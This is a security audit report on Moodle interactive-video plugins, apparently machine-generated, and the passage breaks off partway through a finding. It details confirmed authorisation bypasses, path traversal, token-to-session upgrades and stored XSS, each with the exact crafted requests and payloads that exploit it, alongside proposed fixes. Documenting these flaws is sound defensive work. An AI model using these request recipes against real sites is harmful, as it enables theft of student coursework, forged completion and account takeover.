# Security audit — surfaces never previously examined

Produced 2026-08-11 by an adversarial sweep of every mod_interactivevideo surface the earlier
reviews did not cover, plus the fifteen `local_iv*` complements and `mod_flexbook`.
Each finding below survived an independent verification pass that was instructed to refute it.

**54 confirmed** out of 61 candidates (7 refuted).

| Severity | Count |
|---|---|
| critical | 2 |
| high | 26 |
| medium | 12 |
| low | 13 |
| info | 1 |

| Repository | Findings |
|---|---|
| `mod_interactivevideo` | 31 |
| `local_ivreaction` | 9 |
| `local_ivform` | 6 |
| `local_ivanalytics` | 2 |
| `local_ivannotation` | 2 |
| `mod_flexbook` | 1 |
| `local_ivpoll` | 1 |
| `local_ivquiz` | 1 |
| `local_ivofficeviewer` | 1 |

---

## CRITICAL

### local_ivanalytics save_progress: arbitrary write to any log row and any user's completion record

**Where:** `/Users/uaiblaine/dev/moodle-local_ivanalytics/classes/external/save_progress.php:70`  
**Verdict:** CONFIRMED

execute() calls require_login() with no course, never calls validate_context(), and never checks a capability. It json_decodes the caller-supplied $logdata blob and passes it straight to the DB: line 66 insert_record('interactivevideo_log', $record) and line 70 update_record('interactivevideo_log', $record). Every column of the row -- id, userid, cmid, annotationid, char1..3, intg1..4, text1..3, completionid -- comes from the request. Because update_record keys only on the payload's 'id', any row in the table can be rewritten. Line 124 then does set_field('interactivevideo_completion', 'completiondetails', <payload>, ['cmid' => $record['cmid'], 'userid' => $record['userid']]), again with both selectors taken from the payload, and the stored percentage/xp values at lines 116-121 are the client's own numbers. local_ivanalytics\ivcompletion::get_state() (classes/ivcompletion.php:84-112) reads exactly that completiondetails field and that log row to decide the watchedpercentage and requiredsegments completion rules, so forged values grant activity completion. Registered ajax=true in db/services.php:38 with no 'capabilities' entry.

**How it fails:** A student enrolled in any course calls local_ivanalytics_save_progress with logdata={"action":"update","id":<victim log id>,"userid":<victim id>,"cmid":<any instance>,"annotationid":<any>,"updatepercentage":1,"validPercentage":100,"completed":1,"xp":9999,"updatecompletionstate":0}. The victim's analytics log row is overwritten and the victim's interactivevideo_completion.completiondetails is replaced; sent with their own userid it marks the video 100% watched and awards arbitrary XP without playing it.

<details><summary>Verification</summary>

Verified against the source; every load-bearing claim holds, and the cmid trap is applied correctly by the candidate.

**1. No authorisation of any kind.** `/Users/uaiblaine/dev/moodle-local_ivanalytics/classes/external/save_progress.php:59` is a bare `require_login()` — no course, no cm, no `validate_context()`, no `require_capability()`. `grep USER classes/external/*.php` returns nothing: `$USER` is never referenced in the whole external directory, so the caller's identity is never compared to anything in the payload. `/Users/uaiblaine/dev/moodle-local_ivanalytics/db/services.php:38-44` registers it `'ajax' => true`, `'type' => 'write'`, no `capabilities` key. `lib/ajax/service.php` gates only on `allowed_from_ajax` + session/sesskey, not on an enabled external service, so any authenticated user reaches it.

**2. The payload is written to the DB verbatim.** Line 61 `json_decode($logdata, true)`, line 66 `insert_record`, line 70 `update_record('interactivevideo_log', (object)$record)` keyed on the payload's own `id` (line 69). I checked `PARAM_TEXT` is not a mitigation: `core\param::clean_param_value_text()` (`moodle-501/public/lib/classes/param.php:838+`) does `fix_utf8()` + `strip_tags()` only — quotes and braces survive, so the JSON decodes intact. `pgsql_native_moodle_database::update_record()` (line 1378-1395) drops keys that are not real columns, so the decoration fields (`action`, `validPercentage`, `xp`, `updatecompletionstate`, …) are harmlessly filtered while every real column of `interactivevideo_log` — `userid`, `cmid`, `annotationid`, `completionid`, `intg1-6`, `char1-6`, `text1-3` (`db/install.xml:99-123`) — is written from the request. Any row in the table, by id, belonging to any user in any course.

**3. The completion write is doubly attacker-selected.** Line 124-127 `set_field('interactivevideo_completion', 'completiondetails', json_encode($cdetails), ['cmid' => $record['cmid'], 'userid' => $record['userid']])` — both selectors come from the payload, and the stored entry's `percentage` (line 116) and `xp` (line 117) are the client's numbers. The `cmid` here is the interactivevideo *instance* id, not `course_modules.id` — consistent with line 139 `get_coursemodule_from_instance('interactivevideo', $record['cmid'])` and with the client (`amd/build/main.min.js.map`, `cmid: self.interaction`). The candidate says "<any instance>", so it gets the trap right; the finding does not depend on misreading it.

**4. The forged value is authoritative for completion.** `mod_interactivevideo/classes/completion/custom_completion.php:154-158` dispatches unknown rules to `$subplugin\ivcompletion::get_state()`, and `local_ivanalytics/classes/ivcompletion.php:84-112` reads exactly `interactivevideo_completion.completiondetails` for `['userid' => $userid, 'cmid' => $cm->instance]`, decodes the entry whose `id` matches the analytics item, and returns `$percentage >= $expectedpercentage`. The `requiredsegments` rule (lines 113-150) reads `interactivevideo_log.text3` for the same user — also fully writable via line 70. So both custom completion rules are decided by data the endpoint lets any student write for themselves or for anyone else.

**5. This is a parallel path around protections already shipped.** `mod_interactivevideo/ajax.php:193-227` (`save_progress`) now does `resolve_instance_context()`, `require_login($cm->course, false, $cm)`, `require_capability('mod/interactivevideo:view')` and `require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport')`, and `locallib.php:589-600, 649-669` rejects unknown interaction ids, clamps per-item XP to the configured maximum, and recomputes percentage/XP server-side. The ivanalytics WS writes the same two tables with none of that.

One nuance in the failure_scenario, not a refutation: this endpoint never touches `interactivevideo_completion.xp`, so "awards arbitrary XP" is indirect rather than immediate. The forged `xp` sits inside `completiondetails`, and it reaches the gradebook on the next legitimate `mod_interactivevideo` save, where `locallib.php:651-663` sums `report_helper::sum_earned_xp()` over *all* stored details whose id is in `completeditems` (`report_helper.php:376-391`) while clamping only the item currently being toggled — so a forged entry planted for an already-completed gradable interaction is summed unclamped. Reachable, one step removed. The primary consequences — arbitrary rewrite of any log row and any user's `completiondetails`, and self-granting activity completion without watching — hold exactly as written.

Severity stays critical: privilege required is "any authenticated user, no capability", the write crosses the user boundary site-wide, and it is the same class as the completion/log IDORs already treated as critical in PR #3.

</details>

---

### local_ivform download_submission_files: zips files from any context with no login, context validation or capability check

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/download_submission_files.php:85`  
**Verdict:** CONFIRMED

execute() performs only validate_parameters(). There is no require_login(), no validate_context(), no require_capability(), and $contextid is never compared to anything derived from $submissionid. Line 85 calls $fs->get_area_files($contextid, 'mod_interactivevideo'|'mod_flexbook', 'text1', $submissionid, ...) with both ids straight from the request, then packs the results into a zip and copies it into the caller's own draft area (lines 173-192), returning a draftfile URL the caller owns. The 'text1' area of mod_interactivevideo is where local_ivform stores every student's uploaded submission files (submitform_form.php:1095). $isflexbook lets the same call target mod_flexbook. The multi-submission branch is worse: line 116 builds $submissiondir = $tempdir . '/' . $submission['name'] . ' - ' . $submission['id'] with 'name' taken verbatim from the caller's JSON, so '../..' segments make mkdir()/copy_content_to() create directories and write file contents outside $CFG->tempdir. Registered ajax=true in db/services.php:38.

**How it fails:** A student in course A (or any session holding a sesskey) calls local_ivform_download_submission_files with contextid=<module context of an activity in course B>, submissionid=<a log id from course B>, filename=x, fieldid=0, options=[]. The response is a draftfile.php URL under the attacker's own user context containing another student's uploaded coursework from a course the attacker is not enrolled in.

<details><summary>Verification</summary>

Read end to end; the finding holds, with one wording correction.

THE ENDPOINT HAS NO AUTHORISATION AT ALL. /Users/uaiblaine/dev/moodle-local_ivform/classes/external/download_submission_files.php:69-95 — execute() calls only self::validate_parameters() (lines 73-80). No require_login(), no validate_context(), no require_capability(). A grep for require_login/require_capability/validate_context/has_capability across classes/ hits only submitform_form.php and form_fields/base.php; neither external class has any check. Line 85 ($fs->get_area_files($contextid, $filecomponent, 'text1', $submissionid, ...)) and line 92 take $contextid and $submissionid straight from the request, and the two are never correlated with each other or with the caller.

THE IDS ARE WHAT THE CANDIDATE SAYS, AND THE cmid TRAP DOES NOT RESCUE IT. The files are written at classes/submitform_form.php:1093-1099: file_save_draft_area_files($newdraftitemid, $data['contextid'], $filecomponent, 'text1', $data['id']), where $data['id'] is the interactivevideo_log / flexbook_log row id inserted at line 1002 and $data['contextid'] is the module context. The WS tuple is (module contextid, log id) — no cmid is involved anywhere in this endpoint, so the "cmid is really the instance id" trap cannot turn this into a false positive. The client confirms the semantics: amd/src/reportview.js:136-141 and :1022-1030 pass submissionid = <log id>, contextid = annotation.contextid.

THE BOUNDARY REALLY IS CROSSED. The legitimate path to these files is interactivevideo_pluginfile() at /Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-517, which for text1 does require_login($course, true, $cm) — enrolment plus availability in that course. The WS reads the same area with no course check and then create_file_from_pathname()s the zip into the caller's OWN user draft area (lines 140-153 and 175-189), returning a draftfile.php URL the caller owns. Every access control on the source files is bypassed, cross-course included. $isflexbook (line 82) points the same read at mod_flexbook.

CORRECTION TO THE TITLE/DETAIL: it is not reachable without login. db/services.php:38-44 registers it ajax => true with no loginrequired => false, so core_external\external_api::call_external_function() (moodle-501/public/lib/external/classes/external_api.php) enforces isloggedin() + require_sesskey() before dispatch. The required privilege is therefore any authenticated session — precisely the actor in the failure_scenario (a student holding a sesskey), so the scenario itself survives intact. It is also exported to MOODLE_OFFICIAL_MOBILE_SERVICE, so a plain user token reaches it via webservice/rest/server.php with no sesskey at all. Guessing cost is near zero in the realistic in-activity case: a student knows their own contextid and their own log id, neighbouring log ids in the same context belong to other students, and a mismatched pair merely throws nofiles (line 98) — a clean enumeration oracle.

PATH TRAVERSAL IN THE MULTI-SUBMISSION BRANCH CONFIRMED. Line 116: $submissiondir = $tempdir . '/' . $submission['name'] . ' - ' . $submission['id'], with $submission decoded from $options (PARAM_RAW, line 88) and name never sanitised. mkdir($submissiondir) (line 117) creates the final component through ../ segments, and $file->copy_content_to($submissiondir . '/' . $newname) (line 124) reaches stored_file::copy_content_to() -> filesystem->copy_content_from_storedfile() -> a bare copy(), with no path validation in core. Attacker-supplied filenames survive too (only the field-N_ prefix is stripped at line 123), so the written file's name is attacker-chosen via a file he uploaded himself.

ONE THING THE FIX MUST NOT GET WRONG (CLAUDE.md learner-path trap): reportview.js:1022-1030 is a STUDENT downloading their own submission, so this cannot be gated on mod/interactivevideo:viewreport alone. The check must be "owner of the log row, or holder of the report capability in the context derived from the log row", with the context derived from the record rather than from the contextid parameter.

Severity stays critical: any authenticated user (guest included where guest access is on) can exfiltrate arbitrary students' submitted coursework from courses they are not enrolled in, plus an arbitrary-location file write.

</details>

---

## HIGH

### iframe token parameter on view.php turns any mobile web-service token into a full browser session, skipping every core token check

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/view.php:50`  
**Verdict:** CONFIRMED

view.php:50-56 runs before require_login: when `iframe=1` and the visitor is not logged in it takes `token` (PARAM_TEXT) and calls \mod_interactivevideo\output\mobile::login_after_validate_token($token, $cm->id). That method (classes/output/mobile.php:77-102) does a single query joining {external_tokens} to {user} on `t.token = :token AND s.shortname = MOODLE_OFFICIAL_MOBILE_SERVICE` and then calls complete_user_login($user) — which mints a real, persistent web session cookie for the whole site, not the throw-away session core uses for web services.

Every check core performs on the same credential is missing. Compare webservice_server::authenticate_by_token() and check_access() in /Users/uaiblaine/dev/moodle-501/public/webservice/lib.php:1060-1195: token->validuntil (mobile tokens are issued with a 12-week expiry by \core_external\util::generate_token_for_current_user), token->iprestriction, token->sid session existence, tokentype, `s.enabled` on the external service, $CFG->enablewebservices, maintenance mode, and user->deleted / ->confirmed / ->suspended / auth == 'nologin' / expired password. None appear in the query or around it. The `contextid` key bound into the params array (mobile.php:89) is never referenced in the SQL, so the token is also not tied to the course module being opened — any cmid works.

Consequences that follow directly: an expired token still logs in; an IP-restricted token works from any address; a suspended user keeps a working login (admin/user.php:127-137 destroys sessions on suspension but leaves external_tokens intact); disabling the mobile service — the standard containment step after a token leak — does not close this door. And because the token travels in the URL query string of a page that then embeds third-party players and CDN scripts, it lands in web-server logs, browser history and proxy logs, from which it now yields interactive site access rather than just API access.

**How it fails:** Anyone holding a mobile app token for user U (leaked from a shared device, a proxy/web-server log, a browser history entry, or a token whose validuntil has already passed) requests /mod/interactivevideo/view.php?id=<any interactivevideo cmid>&iframe=1&token=<token> with no session cookie. complete_user_login() runs and the response sets a MoodleSession cookie authenticated as U; the attacker then browses the whole site as U — grades, messages, and any teacher/admin privileges U holds — even if the token expired, was IP-restricted, U was suspended, or the mobile service was disabled.

<details><summary>Verification</summary>

I tried to refute this and could not. The mechanism, the reachability, and all but one of the listed missing checks are real.

**The pre-auth path is reachable exactly as described.** `view.php:25-46` only requires `config.php`, `locallib.php`, `completionlib.php`, `gradelib.php` — none of which call `require_login` at top level (verified: no top-level `require_login` in `locallib.php`). `$iframe = optional_param('iframe', 0, PARAM_INT)` at `view.php:35` is attacker-controlled, and `view.php:50-56` runs *before* `require_login($course, true, $cm)` at `view.php:58`. So an anonymous request to `view.php?id=<cmid>&iframe=1&token=<t>` reaches `\mod_interactivevideo\output\mobile::login_after_validate_token()` with no session.

**The cmid trap does not apply here and does not refute.** At `view.php:52` the argument is `$cm->id`, and `$cm` genuinely comes from `get_coursemodule_from_id()` (`view.php:39`) or `get_coursemodule_from_instance()` (`view.php:45`), so `context_module::instance($cmid)` at `mobile.php:79` is correct usage. But it is also irrelevant: the `contextid` key bound at `mobile.php:89` never appears in the SQL (`mobile.php:81-92` references only `:token` and `:shortname`). I checked this cannot break the query — `fix_sql_params()` throws only when `$count > count($params)` (`moodle-501/public/lib/dml/moodle_database.php:957`); here 2 placeholders vs 3 params, so the extra key is silently dropped and the statement executes. The token is therefore not bound to any course module — any `id` works.

**`complete_user_login()` performs zero validation.** `moodle-501/public/lib/moodlelib.php:4114-4117` goes straight to `\core\session\manager::login_user($user)`. It does not check `deleted`, `suspended`, `confirmed`, `auth`, or password expiry. It mints an ordinary persistent site session cookie, not a WS-scoped one. `require_login()` at `view.php:58` then passes, and `require_login()` does not re-check `suspended` for an established session.

**The missing checks are real.** Compare `webservice_server::authenticate_by_token()` / `check_access()` in `moodle-501/public/webservice/lib.php:1057-1195`, which enforces `tokentype` (:1157), `validuntil` (:1166), `sid` session existence (:1171), `iprestriction` (:1178), maintenance mode (:1064), `deleted` (:1069), `confirmed` (:1079), `suspended` (:1089), password expiry (:1104), `auth == 'nologin'` (:1117). The plugin's query at `mobile.php:81-92` joins `{user}` with no predicate on any user column, and joins `{external_services}` on `shortname` only — no `s.enabled`, no `$CFG->enablewebservices`.

**Expiry bypass is durable, not theoretical.** `\core\external\util::generate_token_for_current_user()` (`moodle-501/public/lib/external/classes/util.php:423-424`) sets `validuntil = timecreated + $CFG->tokenduration` (12 weeks) on every mobile token. Expired PERMANENT tokens are never purged by cron — `\core\task\session_cleanup_task::execute()` (`.../task/session_cleanup_task.php:53-54`) deletes only `EXTERNAL_TOKEN_EMBEDDED`. Core removes them lazily, on paths this endpoint never touches. So a token expired months ago still authenticates here.

**Containment bypass confirmed.** `admin/user.php:127-137` sets `suspended = 1` and calls `\core\session\manager::destroy_user_sessions()`, but does not touch `external_tokens`. A suspended user re-mints a full interactive session through this endpoint. Same for disabling the mobile service, which leaves the token rows intact.

**One sub-claim is wrong:** `user->deleted` is *not* exploitable — `delete_user()` deletes all of the user's tokens at `moodle-501/public/lib/moodlelib.php:3694`. Every other listed check is genuinely absent.

**Exposure is amplified by the plugin itself.** `templates/mobile.mustache:28` puts the token in the query string of the `core-iframe` `src`, so it lands in the site's own webserver access logs and browser history on every mobile view — and now yields an interactive session rather than API access.

**Severity corrected critical → high.** The precondition is possession of a valid mobile-service bearer token, so this is not an unauthenticated-from-nothing compromise, and a token holder gains no vertical escalation over their own account. What is real and serious is (a) the credential-to-session upgrade past every core validation, and (b) total failure of the standard containment levers — suspend + force logout, IP restriction, token expiry, disabling the mobile service. That is a revocation-bypass authentication defect, high rather than critical.

Fix: replace the hand-rolled query at `classes/output/mobile.php:81-92` with core's own validation (reject non-PERMANENT tokens, enforce `validuntil`, `iprestriction`, `s.enabled`, `$CFG->enablewebservices`, and run the user through `core_user::require_active_user($user, true, true)`), scope the token to the requested context instead of binding `contextid` and discarding it, and prefer a short-lived single-use nonce over accepting a long-lived WS token in a URL.

</details>

---

### quicksettings_form updates any interactivevideo instance chosen by the caller after authorising against an unrelated context

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/quicksettings_form.php:46`  
**Verdict:** CONFIRMED

This is the write path behind manage.php's list tab (amd/src/manage.js:661,719) and the course-page quick edit (amd/src/quickform.js:53, amd/src/launch.js:598). check_access_for_dynamic_submission() (line 46) requires mod/interactivevideo:edit on get_context_for_dynamic_submission(), which is simply \context::instance_by_id($contextid) with contextid taken from the payload (lines 37-40). process_dynamic_submission() then writes to a completely different, equally caller-supplied id: line 243 `$data->id = $fromform->interaction;` followed by line 278 `$DB->update_record('interactivevideo', $data)`, and line 281 `$DB->set_field('course_modules', 'showdescription', $fromform->showdescription, ['id' => $fromform->cmid])`. `interaction` and `cmid` are plain hidden PARAM_INT fields (lines 374-377). Nothing verifies that the instance or the course module lives in the context that passed the capability check, and nothing verifies the cmid is even an interactivevideo module.

The record written includes `name`, `intro`, `endscreentext` and `posterimage` — `posterimage` is declared PARAM_RAW (line 394) and is rendered unescaped downstream (see the startscreen.mustache finding), so this doubles as a stored-XSS delivery mechanism into activities the actor has no rights over. core_form's dynamic_form web service is a public endpoint: the manage page is not needed to reach the class.

**How it fails:** A teacher with mod/interactivevideo:edit on one interactivevideo in their own course posts to core_form_dynamic_form with formClass=mod_interactivevideo\form\quicksettings_form, contextid=<their own module context> (capability check passes), interaction=<the interactivevideo.id of an activity in another course>, cmid=<that activity's course_modules.id>, name/intro/endscreentext/posterimage of their choosing. The victim activity in the other course is renamed and its intro, end-screen HTML and poster image are replaced for every student who opens it.

<details><summary>Verification</summary>

Traced end to end; the candidate holds, including the cmid trap (here `cmid` genuinely IS `course_modules.id`, and `interaction` IS the `interactivevideo.id` instance id — the JS caller at amd/src/manage.js:644-648 passes both alongside a separate `contextid`, and quicksettings_form.php:284/337 use `cmid` with `purge_course_module_cache`/`get_fast_modinfo(...)->get_cm()`, confirming the meaning at each site).

Authorisation boundary:
- classes/form/quicksettings_form.php:37-40 — `get_context_for_dynamic_submission()` is nothing but `\context::instance_by_id($this->optional_param('contextid', ...))`. `moodleform::optional_param()` (moodle-501/public/lib/formslib.php:1842-1848) reads straight from `$this->_ajaxformdata`, i.e. the POSTed payload.
- Line 46 — `require_capability('mod/interactivevideo:edit', $that same caller-supplied context)`. That is the only authorisation in the class.

Write targets, all separately caller-supplied and never cross-checked against that context:
- Line 243 `$data->id = $fromform->interaction;` → line 278 `$DB->update_record('interactivevideo', $data)` writes `name` (244), `posterimage` (245), `displayasstartscreen` (246), `displayoptions` (240-242), `intro` (249-261) and `endscreentext` (264-276) into ANY `interactivevideo` row by id.
- Line 281 `$DB->set_field('course_modules', 'showdescription', $fromform->showdescription, ['id' => $fromform->cmid])` — an unrestricted write to any `course_modules` row site-wide, of any module type.
- `interaction` and `cmid` are plain hidden PARAM_INT elements (lines 374-377); `posterimage` is a hidden PARAM_RAW element (393-394).

Reachability without the manage page: `core_form_dynamic_form` (moodle-501/public/lib/form/classes/external/dynamic_form.php:53-76) instantiates any subclass of `\core_form\dynamic_form` named in the request, and `\core_form\dynamic_form::__construct` (dynamic_form.php:64-71) runs only `validate_context()` + `check_access_for_dynamic_submission()` on the context the form itself chooses — the attacker's own. It then calls `set_data_for_dynamic_submission()` and, when submitted and validated, `process_dynamic_submission()`.

Adversarial checks that could have refuted it, and why they don't:
- `set_data_for_dynamic_submission()` (52-58) does `get_fast_modinfo($courseid)->get_cm($cmid)` before the write. `modinfo::get_cm()` (moodle-501/public/course/classes/modinfo.php:258-263) only requires the cm to exist in that course — no visibility, enrolment or capability filter — so supplying the victim's own `courseid`+`cmid` pair passes cleanly. It also never compares the cm to `contextid` or to `interaction`.
- `validation()` (455-475) only checks the poster-image draft area. No id ownership check anywhere.
- `$data->cmid` and `$data->displayinline` are harmlessly dropped by `update_record()`'s column filter (moodle-501/public/lib/dml/pgsql_native_moodle_database.php:1381-1390) — the `interactivevideo` table has no such columns (db/install.xml:9-28) — but every other field listed above is a real column and is written.
- The victim sees the change immediately: line 284 purges the modinfo cache for the victim's own `courseid`/`cmid`.
- Actor privilege is realistic, not exotic: `mod/interactivevideo:edit` is CONTEXT_MODULE with archetypes manager + editingteacher (db/access.php:41-49). Any editing teacher in a single course of their own satisfies the check and then writes into any other course — a horizontal boundary break, exactly the class of bug Moodle treats as serious.

The stored-XSS amplification is also real: `posterimage` is written raw (PARAM_RAW, line 394, straight to the DB at 245/278 — the `usecustomposterimage` branch at 287-308 only rewrites the returned value, after the DB write) and is rendered unescaped at templates/player/startscreen.mustache:73 inside a `style="background: url({{{posterimage}}})..."` attribute and :74 in `data-poster`, so the attacker plants script into an activity in a course they have no rights over.

Only correction to the candidate's write-up: it omits that `set_data_for_dynamic_submission()` forces `courseid` to match `cmid`, which is a constraint on the exploit payload but not an obstacle — the attacker knows both. Severity high is correct: authenticated teacher-level privilege required, no site-admin escalation guaranteed, but cross-course tampering plus a stored-XSS delivery path against any viewer of the victim activity.

</details>

---

### reset_form applies bulk edits to an arbitrary list of course modules in an arbitrary course, authorising only on a caller-supplied context

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/reset_form.php:46`  
**Verdict:** CONFIRMED

Reached from manage.php's list tab (amd/src/manage.js:531). check_access_for_dynamic_submission() (line 46) requires mod/interactivevideo:edit on the context whose id the caller supplies (lines 38-41). process_dynamic_submission() then loops over two further caller-supplied values: `$courseid = $fromform->courseid` and `$cmids = explode(',', $fromform->cmids)` (lines 74-76), does `$modinfo = get_fast_modinfo($courseid)` — which performs no access check of its own — and for each cmid writes `$DB->update_record('interactivevideo', $cmdata)` (line 247, with `$cmdata->id = $cm->instance` and optionally `$cmdata->intro = ''`), `$DB->set_field('course_modules', 'showdescription', ..., ['id' => $cmid])` (line 256) and, on the appearance/behavior branch, `$DB->set_field('interactivevideo', 'displayoptions', $displayoptions, ['id' => $cm->instance])` (line 318). No per-cm capability check, no check that the cms belong to the authorised context, and no check that the cm is an interactivevideo at all — so passing the cmid of, say, a quiz whose instance id happens to be N rewrites interactivevideo row N, which is the cmid-is-not-an-instance-id trap in reverse.

**How it fails:** A teacher holding mod/interactivevideo:edit on a single module in course A calls core_form_dynamic_form with formClass=mod_interactivevideo\form\reset_form, contextid=<their module context>, courseid=<course B>, cmids=<comma-separated cmids in course B>, action=reset, resetintro=1, resetappearance=1. Every listed activity in course B loses its intro text and has its display options overwritten, and course_modules.showdescription is rewritten — a destructive cross-course write by a user with no rights in course B.

<details><summary>Verification</summary>

Traced end to end; the failure scenario holds.

**1. The only authorisation is on a caller-supplied context.**
`classes/form/reset_form.php:38-41` returns `\context::instance_by_id($this->optional_param('contextid', ...))` — the raw value from the submitted form data. `:46-47` requires `mod/interactivevideo:edit` on exactly that context and nothing else. Core adds nothing: `lib/form/classes/external/dynamic_form.php:70` does `parse_str($params['formdata'], $formdata)` and constructs the form with `$isajaxsubmission = true`, which in `lib/form/classes/dynamic_form.php:66-68` runs only `external_api::validate_context(<the same caller-supplied context>)`, `$PAGE->set_url(...)` and `check_access_for_dynamic_submission()`. So the entire gate is "do I hold `:edit` somewhere". `db/access.php:41-49` declares `mod/interactivevideo:edit` at CONTEXT_MODULE with `editingteacher` and `manager` — any editing teacher holds it on every module context in their own course.

**2. The writes use a different, unvalidated pair of parameters.**
`reset_form.php:74-76`: `$courseid = $fromform->courseid; $cmids = explode(',', $fromform->cmids); $modinfo = get_fast_modinfo($courseid);`. `get_fast_modinfo()` (`lib/modinfolib.php:58-80`) performs no capability or enrolment check — it just builds `modinfo::instance($courseorid, $userid)`. `course/classes/modinfo.php:258-262` `get_cm()` throws only when the cmid is absent from *that* course; it does not consult `uservisible` or any capability. Nothing anywhere compares `$courseid`/`$cmids` against the context that was authorised.

Then per cm:
- `:251` `$DB->update_record('interactivevideo', $cmdata)` with `$cmdata->id = $cm->instance` (`:182`), `$cmdata->intro = ''` when `resetintro` is set (`:230-233`), and `$cmdata->displayoptions` overwritten from site/course defaults (`:250`). (Candidate said line 247; the actual `update_record` is 251 — line drift only.)
- `:256` `$DB->set_field('course_modules', 'showdescription', $showdescription, ['id' => $cmid])`.
- `:318` on the appearance/behavior branch, `$DB->set_field('interactivevideo', 'displayoptions', $displayoptions, ['id' => $cm->instance])`.

**3. The parameters really are attacker-controlled at submit time.** `formdata` is `PARAM_RAW` and url-decoded wholesale (`dynamic_form.php:40, 70`). `courseid` is a hidden element (`reset_form.php:344`), `cmids` a hidden element at `:342` — and note `setType` at `:343` is applied to `'cmid'`, not `'cmids'`, so `cmids` has no declared type; `MoodleQuickForm::getCleanType` (`lib/formslib.php:2255-2258`) defaults to PARAM_RAW and `detectMissingSetType` (`formslib.php:1465-1468`) only emits `debugging()` under `debugdeveloper`. Submitted hidden values win over the definition-time defaults, so `get_data()` returns whatever the caller posted. `validation()` (`:457-460`) returns an empty array.

**4. The cmid trap does not rescue it.** Here `$cmid` genuinely *is* `course_modules.id` — `$modinfo->get_cm($cmid)` and the `course_modules` `set_field` at `:256` are both correct, and `$cm->instance` is correctly used for the `interactivevideo` writes. The code is internally consistent about the id meanings; the defect is purely the missing binding between the authorised context and the target course/cms. Applying the trap in reverse also confirms the candidate's secondary point: there is no `$cm->modname` check, so feeding a non-interactivevideo cmid yields `$cmdata->id = <that module's instance id>` and `update_record('interactivevideo', ...)` against whatever interactivevideo row carries that id (`$customdata['posterimage']`/`['displayoptions']` are merely undefined-key warnings, not fatals under PHP 8).

**5. Intended flow confirms the gap.** `manage.php:30-33` gates the page with `require_course_login($courseid)` + `require_capability('mod/interactivevideo:manage', $coursecontext)`, and `amd/src/manage.js:521-536` posts `{courseid, cmids: ids.join(','), contextid: coursecontextid}`. The server re-checks a *different* capability (`:edit`) on a *client-supplied* context and never re-derives the course. An editing teacher in course A can therefore post `contextid=<their own module context in A>, courseid=<B>, cmids=<cm ids in B>, action=reset, resetintro=1, resetappearance=1` and blank the intro, rewrite `displayoptions` and flip `showdescription` on activities in course B, where they hold nothing. Course-module ids are sequential and `get_cm()` failure/success is a clean oracle for enumeration.

Severity: high is right — cross-course destructive write crossing a real privilege boundary (teacher scoped to their own courses), reachable with a single WS call and the actor's own sesskey. Impact is bounded to activity descriptions and display settings rather than user data, which is why it is not critical.

</details>

---

### bulk_upload_form imports interactions into any interactivevideo instance id supplied by the caller

**Where:** `/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/bulk_upload_form.php:46`  
**Verdict:** CONFIRMED

This is the zip-import modal opened from the interactions.php editor (amd/src/editannotation.js:2624). check_access_for_dynamic_submission() (line 46) requires mod/interactivevideo:edit on the caller-supplied contextid (lines 38-41). process_dynamic_submission() then inserts rows with `$newannotation->annotationid = $fromform->annotationid` and `$newannotation->courseid = $fromform->courseid` (lines 125-127) — both plain hidden PARAM_INT fields (lines 208-212) — via `$DB->insert_record('interactivevideo_items', ...)` at line 128. Per this codebase's convention `annotationid` is the interactivevideo instance id, i.e. the activity the interactions are attached to; it is never checked against the context that passed the capability test. Line 74 additionally builds `$coursecontext = \context_course::instance($fromform->courseid)` and line 178 calls `$contentbank->create_content_from_file($coursecontext, ...)`, writing a content-bank item into that unvalidated course. The imported JSON is attacker-controlled (lines 109-112 even undo HTML entity encoding before decoding), so the injected item content is arbitrary HTML rendered to the victim activity's learners.

**How it fails:** A teacher with mod/interactivevideo:edit on one activity uploads a crafted zip through the import modal but sets annotationid=<the interactivevideo.id of an activity in a course they cannot access> and courseid=<that course>. Interactions carrying arbitrary HTML/JS appear inside the victim activity for its students, and a content-bank item is created in the victim course under the attacker's user id.

<details><summary>Verification</summary>

Traced end to end; the candidate holds, including under the cmid-means-instance-id trap.

**1. The capability is checked on a caller-supplied context, and nothing else.**
`/Users/uaiblaine/dev/moodle-mod_interactivevideo/classes/form/bulk_upload_form.php:38-41` derives the context from `optional_param('contextid')`, and `:46-48` does `require_capability('mod/interactivevideo:edit', ...)` on it. Core calls both from the `core_form\dynamic_form` constructor (`/Users/uaiblaine/dev/moodle-501/public/lib/form/classes/dynamic_form.php:68-70`) and then nothing further gates `process_dynamic_submission()`. `core_form\external\dynamic_form::execute()` (`/Users/uaiblaine/dev/moodle-501/public/lib/form/classes/external/dynamic_form.php:64-74`) instantiates ANY `core_form\dynamic_form` subclass from the raw `formdata` string, so the endpoint is reachable directly, not only through the modal — every hidden field is attacker-chosen.

**2. `annotationid` is the real link to the activity, and it is a free-floating hidden field.**
`bulk_upload_form.php:216-217` declares `annotationid` as a plain hidden `PARAM_INT`; `:126-128` writes `$newannotation->annotationid = $fromform->annotationid` straight into `insert_record('interactivevideo_items', ...)`. It is never compared against `$fromform->contextid` — the only value the capability test covered.

Applying the trap rather than assuming it: `interactivevideo_items.annotationid` really is the **instance id** here, confirmed at three independent read sites — `locallib.php:100` (`get_items()` → `get_records('interactivevideo_items', ['annotationid' => $interactivevideo])`), `locallib.php:334`, `locallib.php:1712`, and `lib.php:408` (instance delete). The repo states it outright in the comment at `locallib.php:248-250`: "The item's annotationid is the only trustworthy link back to an activity: cmid and contextid on that table are written from import payloads, so they are data, not an authorisation source." The already-hardened read path proves reachability: `ajax.php:109-121` `get_items` resolves the module from the instance id and returns every row matching `annotationid`, so rows planted under a victim instance id are served to that activity's learners. (`$newannotation->cmid = $fromform->id` at `:125` is the course_modules.id — the JS passes `id: coursemodule` at `amd/src/editannotation.js:2612` — but that column is not the lookup key, so it does not constrain anything either way.)

**3. The JSON payload is fully attacker-controlled.**
